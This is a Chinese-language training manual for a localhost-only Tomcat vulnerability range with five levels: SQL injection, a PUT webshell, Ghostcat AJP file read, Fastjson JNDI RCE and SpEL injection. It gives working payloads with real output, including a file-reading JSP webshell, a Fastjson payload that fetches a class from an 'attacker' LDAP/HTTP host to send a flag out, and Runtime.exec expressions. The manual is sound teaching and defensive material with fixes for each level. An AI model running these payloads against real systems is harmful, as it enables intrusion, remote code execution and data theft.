# Tomcat 注入练习手册

配套靶场：`~/代码库/靶场/tomcat-injection/`（独立 compose，不并入根编排）

---

## 写在前面

这份靶场把三类"注入"放在了一起，因为它们虽然长得完全不像，本质却是同一件事：
**把用户可控的数据，送进了一个会把它当"指令/结构"解释的解释器里**。

- L1 SQLi：字符串进了 SQL 解析器，`1 OR 1=1` 从"数据"变成"条件"
- L2 PUT：HTTP 方法进了 Tomcat 的静态资源处理器，`readonly=false` 让写请求被接受
- L3 Ghostcat：AJP 属性进了 Servlet 容器的"内部转发"逻辑，`include.path_info` 指向谁就读谁
- L4 Fastjson：JSON 里的 `@type` 进了反序列化器，变成"实例化哪个类"
- L5 SpEL：表达式字符串进了表达式引擎，`T(类名)` 从"取值"变成"调静态方法"

前两类是"应用/容器配置写错"，后三类是"组件把数据当代码执行"。这正好覆盖你在护网和 CTF 里
最常遇到的两种注入形态。

这份手册要做完五件事：

- 把每一关的**漏洞成因**拆到能指着某一行说"就是这里"
- 给每关**可复制的过关步骤**，附真实输出（不是想象的命令）
- 讲清楚**为什么这么打**，而不是只给 payload
- 第 8 节把搭建过程中真实踩的坑按"错误结论原文 → 实测反证 → 正确说法"复盘
- 收尾到**修复**：每一关正确的写法长什么样

**前置**：会发 HTTP 请求（curl）、看得懂简单 Java、知道 SQL 的 `UNION SELECT` 是什么。
不需要懂 AJP 协议——第 5 节会把用到的那几个字节讲清楚；不需要懂 LDAP——第 6 节的事件链会说明白。

一份文档、一条命令链，全部在本机实测过（macOS arm64 / Docker 29.7.2 / Tomcat 8.5.19 /
MySQL 8.0 / Python 3.12，2026-11-23）。标注「源码」的是读代码得出的，
标注「实测」的是跑出来的，两者不混。

---

## 0. 三分钟把环境跑起来

```bash
cd ~/代码库/靶场
./tomcat-injection/up.sh
```

`up.sh` 做三件事：构建三个镜像 → 启动三个容器 → 跑 `setup.sh` 清空上一轮 attacker 事件。
本机默认 buildx 会因为 `~/.docker/buildx` 不可写报 `operation not permitted`，
脚本已经封了三级回退（临时 `BUILDX_CONFIG` → 经典 builder），不用手动干预。

起来之后应该看到（实测）：

```
[*] 五关入口：
  L1 SQLi        http://127.0.0.1:19200/sqli?id=1
  L2 PUT shell   PUT http://127.0.0.1:19200/shell.jsp/   (CVE-2017-12615)
  L3 Ghostcat    AJP 127.0.0.1:19201                     (CVE-2020-1938)
  L4 Fastjson    POST http://127.0.0.1:19200/fastjson     + LDAP attacker:1389
  L5 SpEL        POST http://127.0.0.1:19200/spel?expr=...
  attacker 事件  http://127.0.0.1:19202/events
```

三个容器、三个端口（实测 `docker ps`）：

```
tomcat-injection-app       127.0.0.1:19200->8080/tcp, 127.0.0.1:19201->8009/tcp
tomcat-injection-db        3306/tcp                    # 不映射宿主机，内网
tomcat-injection-attacker  127.0.0.1:19202->8000/tcp   # LDAP 1389 只在容器网内
```

- `19200` → 容器 8080：一个 Tomcat 8.5.19 承载 L1/L2/L4/L5 的全部 Web 入口
- `19201` → 容器 8009：AJP 端口，L3 Ghostcat 专用
- `19202` → 攻击者 HTTP：托管 `.class`、接收 flag、提供 `/events` 和 `/reset`

为什么钉 8.5.19（`tomcat/Dockerfile:5-8`，源码）：

- CVE-2017-12615（PUT 写 shell）影响 8.5.0 ~ 8.5.19
- CVE-2020-1938（Ghostcat）影响 8.5.x < 8.5.51

这一个版本同时中两个中间件洞，不用起两套 Tomcat。

打开首页 `http://127.0.0.1:19200/` 会跳到 `/home`，列出五关。
打之前清一次事件，避免上一关痕迹混进来：

```bash
./tomcat-injection/setup.sh
curl -s http://127.0.0.1:19202/events
```

**停**：

```bash
docker compose -f tomcat-injection/compose.yml down
```

> 这些端口上跑的是真漏洞环境（L2 能写文件、L4 能执行代码）。所有端口只绑 `127.0.0.1`，
> 别改成 `0.0.0.0`，别放进多人共用的网络。

---

## 1. 原理：五句话钉死

### 1.1 注入的本质是"数据越界成指令"

每一关都有个"解释器"：SQL 解析器、DefaultServlet、Servlet 容器、反序列化器、SpEL 引擎。
正常数据流进去应该只被当值看；当拼接`/@type`/`T()` 让数据带上结构，解释者就把一部分数据
当成语法执行了。**防御的根不在"过滤坏字符"，而在"别让数据有机会变成语法"**——
参数化查询、`SimpleEvaluationContext`、关闭 `@type`，都是这条思路。

### 1.2 SQLi：字符串拼接把参数变成 SQL 文本

`SqliServlet.java:57` 只有一行：

```java
sql = "SELECT id, username, password, secret FROM users WHERE id = " + id;
```

`id` 是请求参数。传 `1` 时 SQL 是 `... id = 1`；传 `-1 union select ...` 时，
整段 `union` 被拼进 SQL 文本，数据库解析时把它当**查询结构**而非数据。
字符型入口（`:59`）多了单引号，要先闭合引号再注释掉后面：

```java
sql = "... WHERE name = '" + name + "'";
```

### 1.3 PUT 写 shell：一个配置开关 + 一个路径 trick

Tomcat 的 `DefaultServlet` 有个 `readonly` 参数，默认 `true`，拒绝 PUT/DELETE。
靶场在 `tomcat/conf/web.xml` 里显式设成 `false`，PUT 就被接受了。
但直接 `PUT /shell.jsp` 会被 `JspServlet` 拦下来（`.jsp` 归它管，不归 DefaultServlet）。
经典绕过是 URL 末尾加斜杠：`PUT /shell.jsp/`。容器把带尾斜杠的路径当"目录请求"，
交给 DefaultServlet 写盘，写到磁盘上就成了 `shell.jsp`，再普通访问就会被执行。

### 1.4 Ghostcat：AJP 的 include 属性是"内部转发"的开关

AJP 是 Tomcat 和前端 httpd 之间的私有二进制协议。它支持一组
`javax.servlet.include.*` 属性——本来是给"服务器内部 forward"用的：
“把请求转发到 `/WEB-INF/xxx`，但对外 URI 保持不变”。
漏洞在于：这些属性**可以从外部 AJP 请求里直接送进来**，容器就真按内部转发处理，
`include.path_info` 指向谁就编译/读出谁，绕过了 HTTP 层对 `WEB-INF/` 的 404 保护。

### 1.5 Fastjson / SpEL：两个"自动执行"的入口

- Fastjson 1.2.24 的 `JSON.parseObject` 认 JSON 里的 `@type`，反序列化时会自动调
  目标类的 setter。`com.sun.rowset.JdbcRowSetImpl` 的 `setDataSourceName` +
  `setAutoCommit` 组合会触发 JNDI lookup——这就是 RCE 的入口。
- SpEL 的 `T(全限定类名)` 语法能引用任意类并调静态方法。
  `parser.parseExpression(用户输入).getValue()` 相当于把 JVM 交给用户。

### 1.6 整条链

```
L1  用户输入 id ──字符串拼接──> SQL 文本 ──> 数据库执行 union ──> 读 secret 列
L2  PUT /shell.jsp/ ──readonly=false──> DefaultServlet 写盘 ──> 访问 shell.jsp?f= 读文件
L3  AJP forward_request + include.path_info ──> JspServlet 读 WEB-INF/web.xml ──> 抠 description
L4  {"@type":JdbcRowSetImpl} ──setter──> JNDI lookup ──> LDAP 给 codebase ──> 下载 class ──> static{} 执行
L5  expr=T(java.nio.file.Files)... ──SpEL 解析──> 静态方法调用 ──> 读 /flag_l5
```

---

## 2. 靶场这一页怎么读

### 2.1 目标侧：`src/` 与 `tomcat/`

- `src/SqliServlet.java`：L1，源码末尾有 PreparedStatement 修复对照
- `src/FastjsonServlet.java`：L4，唯一问题行是 `JSON.parseObject(json)`
- `src/SpelServlet.java`：L5，唯一问题行是 `parseExpression(expr).getValue()`
- `src/IndexServlet.java`：首页导航（映射到 `/home`，原因见第 8 节坑①）
- `tomcat/conf/web.xml`：`DefaultServlet readonly=false`（L2 的开关）
- `tomcat/webapps/ROOT/WEB-INF/web.xml`：注册 Servlet，L3 的 flag 埋在 `<description>`

Servlet 全部预编译成 class 放在 `webapps/ROOT/WEB-INF/classes/`，运行镜像用 JRE 就够，
不需要 JSP 运行时编译。改了源码要重新编译（命令在第 9 节）。

### 2.2 攻击者侧：`attacker/`

`server.py` 一个进程干三件事（源码 `attacker/server.py`）：

- `1389/tcp` 极简 LDAP：手写 BER 编解码，search 时返回 `javaNamingReference`
  指向 HTTP codebase；查询路径决定下载哪个类（当前只认 `/L4`）
- `8000/tcp` HTTP：托管 `L4.class`，`POST /collect` 收 flag，`/events` 看事件，`/reset` 清空
- `L4.class`：由 `attacker/exploit/L4.java` 用 `javac --release 8` 预编译（major 52），
  静态块读容器里的 `/flag_l4` 后回传

LDAP 1389 **不映射宿主机**，只在容器网络里，靠 `attacker` 这个 network alias 解析——
payload 里写死 `ldap://attacker:1389/L4`。

### 2.3 数据库：`initdb/01-init.sql`

MySQL 8.0 启动时自动建 `injection` 库和 `users` 表，flag 在 alice 那行的 `secret` 列：

```
id | name  | username | password | secret
1  | alice | alice    | p@ssw0rd | SECLAB{SQL1_JDBC_CONCAT_PWNED}
```

---

## 3. L1 · Java SQL 注入（JDBC 字符串拼接）

### 3.1 先自己想两分钟

打开 `/sqli?id=1`，看它把 SQL 原文打印出来了。思考：
如果 `id` 不是数字而是一段 SQL，会怎样？4 列查询里怎么让 flag 出现在第 4 列？

### 3.2 载荷与过关步骤（实测）

正常查询：

```bash
curl -s 'http://127.0.0.1:19200/sqli?id=1'
```

```
SQL: SELECT id, username, password, secret FROM users WHERE id = 1
<tr><td>1</td><td>alice</td><td>p@ssw0rd</td><td>SECLAB{SQL1_JDBC_CONCAT_PWNED}</td></tr>
rows=1
```

联合注入（`-1` 让原条件不成立，后面 union 补 4 列）：

```bash
curl -s "http://127.0.0.1:19200/sqli?id=-1%20union%20select%201,2,3,database()"
```

```
SQL: SELECT ... WHERE id = -1 union select 1,2,3,database()
<td>1</td><td>2</td><td>3</td><td>injection</td>
rows=1
```

真正取 flag：

```bash
curl -s "http://127.0.0.1:19200/sqli?id=-1%20union%20select%201,2,3,secret%20from%20users" | grep -o 'SECLAB{[^}]*}'
```

```
SECLAB{SQL1_JDBC_CONCAT_PWNED}
```

三种模式（`mode` 参数，`SqliServlet.java:41,52`）：

- 默认 `union`：正常回显所有列
- `mode=error`：把 `SQLException` 的 message 回显——练报错注入
- `mode=blind`：只给 `BLIND_RESULT=TRUE/FALSE`，不给数据——练布尔盲注逐字符猜

字符型入口用 `?name=`，要先闭引号：`?name=admin%27%20union%20select%201,2,3,secret%20from%20users--+`。

### 3.3 为什么能成

见 1.2 节。`id` 没有做任何类型检查或转义，直接拼进 SQL 文本。
数据库收到的不是"参数值 1"，而是"一段完整的 SQL 语句"。

### 3.4 这一关的防守视角

`SqliServlet.java` 末尾给了修复对照：

```java
String sql = "SELECT id, username, password, secret FROM users WHERE id = ?";
try (PreparedStatement ps = conn.prepareStatement(sql)) {
    ps.setInt(1, Integer.parseInt(id));   // 参数与 SQL 文本分离
    try (ResultSet rs = ps.executeQuery()) { ... }
}
```

`?` 是占位符，参数值在 SQL **编译之后**才绑定，永远不会被当 SQL 语法解析。
这是根治，不是"过滤 `union` 关键字"那种可被大小写/编码绕过的做法。

---

## 4. L2 · PUT 写 webshell（CVE-2017-12615）

### 4.1 先自己想两分钟

`conf/web.xml` 里 DefaultServlet 的 `readonly` 被设成了 `false`。
想想：直接 `PUT /shell.jsp` 为什么不行？`.jsp` 归谁处理？怎么让写请求落到 DefaultServlet 而不是 JspServlet？

### 4.2 载荷与过关步骤（实测）

准备一个读文件的 JSP（写 anywhere，比如 `/tmp/shell.jsp`）：

```jsp
<%@ page import="java.io.*" %><% String f=request.getParameter("f");
if(f!=null){ BufferedReader br=new BufferedReader(new FileReader(f)); String l;
while((l=br.readLine())!=null) out.println(l); br.close(); }
else out.println("SHELL_OK"); %>
```

PUT 上传，**URL 末尾的斜杠是关键**：

```bash
curl -s --max-time 10 -X PUT -H "Content-Type: application/x-jsp" \
  --data-binary @/tmp/shell.jsp -o /dev/null -w 'HTTP %{http_code}\n' \
  "http://127.0.0.1:19200/shell.jsp/"
```

```
HTTP 201
```

确认落盘并执行：

```bash
docker exec tomcat-injection-app ls -la /opt/tomcat/webapps/ROOT/shell.jsp
curl -s 'http://127.0.0.1:19200/shell.jsp?f=/flag_l2'
```

```
-rw-r----- 1 root root 243 Nov 23 03:14 /opt/tomcat/webapps/ROOT/shell.jsp
SECLAB{PUT_SLASH_BYPASS_12615}
```

### 4.3 为什么尾斜杠能绕过

Tomcat 路由按后缀决定用哪个 Servlet：`.jsp` → JspServlet，其他 → DefaultServlet。
`PUT /shell.jsp` 会被 JspServlet 接手，而它不支持 PUT，所以返回 405。
`PUT /shell.jsp/` 的路径末尾是斜杠，被当成"目录型资源"，路由给 DefaultServlet；
`readonly=false` 允许它写，写到磁盘上时尾斜杠被规整掉，文件名就成了 `shell.jsp`。
之后用普通 GET 访问，JspServlet 正常编译执行。

### 4.4 这一关的防守视角

- 生产环境 `readonly` 必须保持默认 `true`（或显式写 `true`）
- 如果确实需要上传，走专门的文件上传接口 + 白名单扩展名 + 存到非 Web 根目录
- 升级到 8.5.20+ / 8.0.47+ / 7.0.82+，该路径被修复
- 纵深防御：Web 目录只读挂载、WAF 拦 PUT 方法

---

## 5. L3 · Ghostcat AJP 文件读取（CVE-2020-1938）

### 5.1 先自己想两分钟

AJP 是二进制协议，不是 HTTP，curl 发不进去。想想：
怎么用一个 Python socket 手拼一个 AJP 包？include 属性长什么样？
（想不出来就直接看 `poc/ghostcat.py`，但建议先自己推一遍。）

### 5.2 载荷与过关步骤（实测）

```bash
cd tomcat-injection
python3 poc/ghostcat.py
```

```
[*] 目标 AJP 127.0.0.1:19201  读取 WEB-INF/web.xml
[*] 状态码: 200
[*] 响应长度: 1609
------------------------------------------------------------
<?xml version="1.0" encoding="UTF-8"?>
<web-app ...>
  <description>SECLAB{GHOSTCAT_AJP_1938_READ}</description>
  ...
------------------------------------------------------------
[+] FLAG: SECLAB{GHOSTCAT_AJP_1938_READ}
```

也可以读别的文件：`python3 poc/ghostcat.py 127.0.0.1 19201 WEB-INF/classes/IndexServlet.class`
（class 是二进制，终端会乱码，但长度对就说明读到了）。

### 5.3 AJP 包怎么拼（把字节讲清楚）

一个 AJP13 请求包 = **包头 + 包体**。

包头（客户端 → 容器）：

```
12 34  <len:2字节>  <payload>
```

- `12 34` 是"客户端发往容器"的 magic（服务器 → 客户端是 `41 42`）
- `<len>` 是 payload 字节数，大端
- **坑**：Tomcat 8.5 的 `processHeader(true)` 检查第一个包的 magic 必须是 `0x1234`，
  直接发 `0x4142` 会报 `Invalid message received with signature [16706]`（详见第 8 节坑③）

包体（`forward_request`，prefix_code = `0x02`）字段顺序：

```
02                     prefix_code = forward_request
02                     method = GET（整数编码，2）
<字符串> HTTP/1.1       protocol
<字符串> /asdf          req_uri —— 故意用不存在的路径
<字符串> 127.0.0.1      remote_addr
<字符串 -1>            remote_host（null 用 -1 表示）
<字符串> 127.0.0.1      server_name
<h:2> 80                server_port（PoC 惯例写 80）
<byte> 00               is_ssl = false
<h:2> 5                 num_headers
...                     5 个请求头，常见头编码成 A0+code 两字节
...                     3 个 attributes（漏洞核心，见下）
FF                      属性列表结束
```

**漏洞核心**就是那三个属性，编码成 `0x0A`（req_attribute）+ 名字 + 值：

```
javax.servlet.include.request_uri  = /
javax.servlet.include.path_info    = WEB-INF/web.xml
javax.servlet.include.servlet_path = /
```

容器看到 include 属性，就当这是一次"内部转发"，把 `path_info` 指向的文件交给
JspServlet 处理。HTTP 层对 `/WEB-INF/` 的 404 保护在这一步被完全绕过。

响应包解析也有个坑：包头 `>HHb` 共 5 字节（magic + len + code），且 **len 字段包含
code 自己**，所以 body 要读 `length - 1` 字节（详见第 8 节坑⑤）。

### 5.4 为什么危害被低估

很多人以为 Ghostcat 只能读配置文件、"不算 RCE"。但如果在 Web 目录下有一个攻击者
可控内容的文件（比如 L2 PUT 上去的 shell，或业务自带的文件上传），
include 属性可以直接把它当 JSP 执行，组合成真正的 RCE。
**这个靶场的 L2 + L3 就是这么一条组合链**，你可以自己试试：先 PUT 一个 shell.jsp，
再用 ghostcat.py 读它——两种路径都能拿到代码执行。

### 5.5 这一关的防守视角

- 升级到 8.5.51+ / 9.0.31+ / 7.0.100+（Ghostcat 修复版本）
- 不用 AJP 就关掉 `<Connector protocol="AJP/1.3">`
- 必须用 AJP 时设 `secretRequired="true"` + 强 secret，并只绑内网地址

---

## 6. L4 · Fastjson 反序列化 JNDI RCE

### 6.1 先自己想两分钟

`POST /fastjson` 把 `json` 参数直接丢给 `JSON.parseObject`。想想：
JSON 里能不能指定"我要什么 Java 类"？如果可以，有没有类在 setter 里会发起网络请求？

### 6.2 载荷与过关步骤（实测）

先清事件：

```bash
curl -s http://127.0.0.1:19202/reset
```

发 payload：

```bash
curl -s --max-time 15 --data-urlencode \
  'json={"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/L4","autoCommit":true}' \
  http://127.0.0.1:19200/fastjson
```

```
parsing: {"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/L4","autoCommit":true}
EX: com.alibaba.fastjson.JSONException: set property error, autoCommit
```

**注意**：响应里报了异常，但利用已经成功了。看事件：

```bash
curl -s http://127.0.0.1:19202/events
```

```
[
  {"kind":"ldap_raw",  "peer":"192.168.176.4", "raw":"..."},
  {"kind":"ldap_bind",  "peer":"192.168.176.4"},
  {"kind":"ldap_search", "peer":"192.168.176.4", "base":"L4"},
  {"kind":"codebase",   "file":"/L4.class", "size":1914, "peer":"192.168.176.4"},
  {"kind":"collect",    "body":"flag=SECLAB{FASTJSON_1224_JNDI_RCE}", "peer":"192.168.176.4"}
]
```

### 6.3 四跳逐个拆

1. **`@type` 指定类**：`JSON.parseObject` 看到 `@type` 就实例化 `JdbcRowSetImpl`
2. **setter 触发**：反序列化按 JSON 字段调 setter，
   `setDataSourceName("ldap://attacker:1389/L4")` 存下地址，
   `setAutoCommit(true)` 内部会 `connect()` → 触发 JNDI lookup
3. **LDAP 给 codebase**：attacker 的 LDAP 返回一个 `javaNamingReference`，
   告诉 JVM "这个类在 `http://attacker:8000/L4.class`"
4. **远程类加载 + 静态块**：Tomcat 的 JVM 下载 `L4.class` 并加载，
   `static {}` 块执行，读容器里的 `/flag_l4`，POST 回 attacker

**为什么报异常还成功**：JNDI lookup 发生在 setter 调用过程中，第 2 步已经完成了
第 3、4 步。setter 之后 fastjson 包装异常只是收尾，不影响已经外带出去的 flag。
**"响应有异常 = 利用失败"是这一关最典型的误判**（第 8 节坑⑥）。

### 6.4 一个必须的开关：trustURLCodebase

JDK 8u191 / 11.0.1 之后默认禁止 JNDI 从远程 codebase 加载类。
现在能拉到的 `eclipse-temurin:8-jdk` 都远新于 8u191，所以靶场在
`tomcat/Dockerfile:52` 显式加了：

```
-Dcom.sun.jndi.ldap.object.trustURLCodebase=true
```

这不是作弊，是还原 2019 年漏洞爆发时的 JDK 环境。不加的表现是：
LDAP 有回连、有 events，但没有 `codebase` 和 `collect`——"有回连没 RCE"。

### 6.5 这一关的防守视角

- 升级 fastjson ≥ 1.2.83 并开 safeMode：`ParserConfig.getGlobalInstance().setSafeMode(true)`，
  `@type` 被完全忽略
- 或换 Jackson / Gson 并关闭 default typing
- 绝不对用户可控 JSON 开 `autoTypeSupport`
- 出站网络策略：即使触发了 JNDI，禁止容器访问外网 LDAP/HTTP 也能断链

---

## 7. L5 · SpEL 表达式注入

### 7.1 先自己想两分钟

`/spel` 让你输入一个"表达式"做计算。想想：一个图灵完备的表达式引擎，
除了算 `1+2`，还能做什么？怎么从"算数"跳到"调 Java 方法"？

### 7.2 载荷与过关步骤（实测）

正常用法：

```bash
curl -s --data-urlencode 'expr=1+2*3' http://127.0.0.1:19200/spel
```

```
expr = 1+2*3
result = 7
```

读 flag：

```bash
curl -s --data-urlencode \
  "expr=new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('/flag_l5')))" \
  http://127.0.0.1:19200/spel | grep -o 'SECLAB{[^}]*}'
```

```
SECLAB{SPEL_T_RUNTIME_ESCAPE}
```

### 7.3 为什么 `T()` 是万能入口

SpEL 的 `T(全限定类名)` 语法用来引用类、调静态方法，是设计给"模板里做复杂计算"的合法功能。
`T(java.nio.file.Files).readAllBytes(...)` 直接调 JDK 静态方法读文件；
换成 `T(java.lang.Runtime).getRuntime().exec(...)` 就是命令执行。
`SpelServlet.java` 的问题就一行：

```java
Object val = parser.parseExpression(expr).getValue();   // expr 来自用户输入
```

默认的 `StandardEvaluationContext` 是"全能力"上下文，等于把整个 JVM 交给用户。

### 7.4 这一关的防守视角

用 `SimpleEvaluationContext`，它只开放属性读取，禁掉 `T()` 和方法调用：

```java
EvaluationContext ctx = SimpleEvaluationContext.forReadOnlyDataBinding().build();
parser.parseExpression(expr).getValue(ctx);   // T() 会直接被拒
```

更根本的：SpEL 不该解析用户可控字符串。真要支持表达式，得自己定义一套受限语法/白名单变量。

---

## 8. 认知纠错：八个错误结论（含原文与实测反证）

按「当时的结论原文 → 为什么这么想 → 实测打脸 → 正确说法」写。
下面每一条都是搭建这个靶场时**真实出现过**的判断和真实报错，不是编的教学案例。

### ① 「首页映射到 `/` 最自然，不会有影响」

- **结论原文**（第一次部署后的判断）：*"首页就是个导航，映射到 `/` 最自然。"*
- **为什么这么想**：`/sqli`、`/fastjson` 都能正常映射，首页没理由特殊
- **实测反证**：L2 的 PUT 全部返回 `HTTP 405`，容器里也没有文件落盘。
  反编译和排查发现：把 Servlet 映射到 `/` 会**顶替 Tomcat 的 DefaultServlet**，
  PUT 请求被自己的 IndexServlet 接走，而它只实现了 doGet。
- **正确说法**：`/` 必须留给 DefaultServlet。首页改映射到 `/home`，
  用 `index.html` 的 meta refresh 跳转（`tomcat/Dockerfile:38-43`）。
  **一个映射改动，直接决定另一个漏洞能不能复现**——这类"配置互相踩"的坑最难查。

### ② 「SQLi 报 `Public Key Retrieval is not allowed` 是账号密码错了」

- **结论原文**（第一次 L1 查询无结果时）：*"连不上 MySQL， probably 用户名/密码写错，或者库没建。"*
- **为什么这么想**：错误看起来像认证失败，且页面没回显数据
- **实测反证**：加 `mode=error` 打开回显，看到原文
  `ERROR: Public Key Retrieval is not allowed`。这是 MySQL 8 驱动
  `caching_sha2_password` 认证的默认安全策略，跟账号密码无关。
- **正确说法**：JDBC URL 加 `allowPublicKeyRetrieval=true`
  （`SqliServlet.java:29-31`），或者改用 `mysql_native_password` 认证插件。

### ③ 「AJP 连不上是端口没映射 / 防火墙挡了」

- **结论原文**（第一次手拼 AJP 收到空响应时）：*"19201 端口映射有问题，或者 Docker 网络不通。"*
- **为什么这么想**：TCP 能连上（没报 ConnectionRefused），但拿不到任何数据
- **实测反证**：`docker logs tomcat-injection-app` 反复出现
  `SEVERE [ajp-nio-8009-exec-N] org.apache.coyote.ajp.AjpMessage.processHeader Invalid message received with signature [16706]`
- **正确说法**：16706 = 0x4142 = "AB"。反编译 `AjpMessage.processHeader(boolean first)` 发现：
  `first=true` 时它期望 magic 是 `0x1234`（4660），`first=false` 才认 `0x4142`。
  **Tomcat 要求 AJP 客户端发的第一个包 magic 是 `0x1234`**，
  必须先发一个握手包（`12 34 00 00`），之后才认 AB。
  这个错误文案极具误导性——它报的是"signature 无效"，实际是"握手阶段顺序不对"。

### ④ 「AJP 请求头用单字节 code 编码就行」

- **结论原文**（拿到 400 之后）：*"method 用整数、uri 用字符串，header 也照着单字节写应该没错。"*
- **为什么这么想**：AJP 常见 header 有编号，直觉上单字节就够
- **实测反证**：穷举 method（整数 2 / 字符串 GET）× header 数量（0/1/3），
  服务端**一律返回同样的 400**（21 字节响应，`01 90 ... 3430 30`）。
- **正确说法**：常见请求头要编码成 `0xA0 + code` **两字节**
  （`poc/ghostcat.py:14-20,91-97`），不是单字节。
  另外 `server_port` 写 80、`remote_host` 用 -1 表示 null、`req_uri` 用不存在的路径——
  这些是公开 PoC 的惯例组合，照抄最省事。

### ⑤ 「AJP 响应读 4 字节头 + length 就是完整 body」

- **结论原文**（写 `recv_packet` 时）：*"包头是 magic(2) + length(2)，读完按 length 取 body。"*
- **为什么这么想**：想当然类比其他协议
- **实测反证**：`struct.unpack('>HHb', head)` 报 `unpack requires a buffer of 5 bytes`——
  包头其实是 5 字节（`>HHb` = 2+2+1），code 也算头的一部分。
  改对后又发现 body 总多读 1 字节，导致下一个包的 magic 变成 4206、
  抛 `bad response magic`。
- **正确说法**：包头是 `>HHb` 共 5 字节；**length 字段包含 prefix_code 本身**，
  所以 body 只读 `length - 1` 字节（`poc/ghostcat.py:98-108`）。

### ⑥ 「Fastjson 响应里抛了异常就是没打成功」

- **结论原文**（第一次发 L4 payload 后）：*"返回 `JSONException: set property error, autoCommit`，利用失败了。"*
- **为什么这么想**：把 HTTP 响应当成唯一判据
- **实测反证**：`curl http://127.0.0.1:19202/events` 里完整事件链已经在：
  bind → search → codebase `/L4.class` → `collect flag=SECLAB{...}`。
- **正确说法**：JNDI lookup 在 setter 执行过程中就完成了，异常是之后包装出来的。
  **外带类漏洞要看攻击者的事件接收端，不要看目标的响应码/异常**。

### ⑦ 「arm64 上直接拉 tomcat/mysql 官方镜像就行」

- **结论原文**：*"Docker 拉个 `tomcat:8.5.19` 和 `mysql:5.7` 就能开始搭。"*
- **为什么这么想**：其他靶场都是这么起的
- **实测反证**：`mysql:5.7` 报 `no matching manifest for linux/arm64/v8`；
  `docker manifest inspect` 直连 registry-1.docker.io 报 `Bad Gateway`；
  国内镜像站（清华/腾讯/华为）都不保留 8.5.19 这种老版本 Tomcat tar.gz（全 404）。
- **正确说法**：Tomcat 走 archive.apache.org 下载 tar.gz（国内没有，只能断点续传，
  实测分 4 次下完 9MB）+ 本地已有的 `eclipse-temurin:8-jre`；
  MySQL 用有 arm64 的 `mysql:8.0`。Servlet 用宿主 javac 17 `--release 8` 预编译成
  major 52。依赖（`deps/`）全部提前下好，构建时零联网。

### ⑧ 「宿主 javac 17 编的 class 能直接给 JDK 8 用」

- **结论原文**（编译 L4.java 时）：*"用系统 javac 编一下就行。"*
- **为什么这么想**：觉得 Java 版本向后兼容
- **实测反证**：javac 17 默认编出 major version 61，JDK 8 最多认 52。
- **正确说法**：`javac --release 8` 显式降版本，编完用
  `javap -verbose ... | grep 'major version'` 确认输出 `major version: 52`。

### 环境坑（不影响原理，但会浪费时间）

- **buildx `operation not permitted`**：`~/.docker/buildx` 不可写，直接
  `docker compose up --build` 会失败。已封进 `./tomcat-injection/up.sh` 三级回退。
- **直接 `PUT /shell.jsp` 返回 405**：必须带尾斜杠 `PUT /shell.jsp/`（见 4.3 节）。
- **`public class` 文件名必须匹配**：Java 要求 `L4.java` 里类名就是 `L4`，改名字要同步改
  LDAP 里的 factory 映射（`server.py:172`）和 HTTP 的 class 路径（`server.py:207`）。
- **attacker 事件混串**：每关开始前 `curl -s http://127.0.0.1:19202/reset`，
  否则上一关的 flag 会留在事件里造成误判。

---

## 9. 自己动手改（不改靶场结构）

五个练习，全部实测过。做完再去看 poc 源码，理解会完全不一样。

### 9.1 L1：换成报错注入

```bash
curl -s 'http://127.0.0.1:19200/sqli?id=1&mode=error'
curl -s "http://127.0.0.1:19200/sqli?id=1%20and%20extractvalue(1,concat(0x7e,database()))&mode=error"
```

关掉回显（`mode` 不传）再发一次，对比两种情况下的信息量。

### 9.2 L1：布尔盲注逐字符猜

```bash
curl -s "http://127.0.0.1:19200/sqli?id=1%20and%20substr(database(),1,1)=%27i%27&mode=blind"
```

输出 `BLIND_RESULT=TRUE`。用二分法逐字符把库名猜出来，写成脚本（stdlib 就行）。

### 9.3 L2：换个 webshell，换种写法

把 JSP 改成只回显 `request.getParameter("cmd")` 的版本，
或者用 `Runtime.getRuntime().exec()` 执行命令（在容器里 `id` 看看）。
体会"写文件"和"执行"是两个独立步骤。

### 9.4 L3：读别的文件

```bash
python3 poc/ghostcat.py 127.0.0.1 19201 WEB-INF/web.xml
python3 poc/ghostcat.py 127.0.0.1 19201 WEB-INF/classes/SqliServlet.class
python3 poc/ghostcat.py 127.0.0.1 19201 META-INF/MANIFEST.MF
```

第二个会输出乱码（class 是二进制），但能读到就说明任意文件读成立。

### 9.5 L4：完全不靠 curl，用 Python stdlib 发

用 `urllib.request.urlopen` + 手拼 `application/x-www-form-urlencoded` body
（参考你其他靶场的 poc 风格），把 payload 发出去，再读 `/events` 判断成功。

### 9.6 L5：换一个 SpEL 逃逸姿势

```bash
curl -s --data-urlencode \
  "expr=T(java.lang.Runtime).getRuntime().exec('id')" \
  http://127.0.0.1:19200/spel
```

注意 `exec()` 返回的是 Process 对象，看的是对象 toString 而不是命令输出——
这正是"能 RCE 不代表能直接回显"的例子。换成读文件的方式才能拿到数据。

### 9.7 改源码后重新编译

改了 `src/*.java` 之后，必须重新编译 class 并重建镜像：

```bash
cd tomcat-injection
/opt/homebrew/opt/openjdk@17/bin/javac --release 8 -encoding UTF-8 \
  -cp deps/servlet-api.jar:deps/fastjson-1.2.24.jar:deps/spring-expression-5.3.30.jar:deps/spring-core-5.3.30.jar:deps/spring-jcl-5.3.30.jar \
  -d tomcat/webapps/ROOT/WEB-INF/classes src/*.java
cd .. && ./tomcat-injection/up.sh
```

别忘 `--release 8`（见第 8 节坑⑧）。

---

## 10. 修复建议：从根治到兜底

### 10.1 L1 SQLi：参数化查询

根治：PreparedStatement + 占位符（3.4 节代码）。
兜底：最小权限数据库账号、WAF 规则、错误信息不外显。
**不要靠过滤关键字**——大小写、注释、编码都能绕过。

### 10.2 L2 PUT：关掉写方法

根治：`readonly=true`（默认就是 true），升级到 8.5.20+。
兜底：Web 目录只读挂载、禁止 PUT 方法进反向代理。
检查命令：`grep -A1 'param-name>readonly' /opt/tomcat/conf/web.xml`。

### 10.3 L3 Ghostcat：升级或关 AJP

根治：升级到 8.5.51+ / 9.0.31+ / 7.0.100+。
不用 AJP 就删掉 Connector；必须用则 `secretRequired="true"` + 强 secret + 只绑内网。
检查命令：`grep -n 'AJP\|8009' /opt/tomcat/conf/server.xml`。

### 10.4 L4 Fastjson：safeMode 或换库

根治：fastjson ≥ 1.2.83 + `ParserConfig.getGlobalInstance().setSafeMode(true)`，
或者换 Jackson/Gson 并关闭 default typing。
兜底：出站网络策略，禁止容器主动外连 LDAP/HTTP。

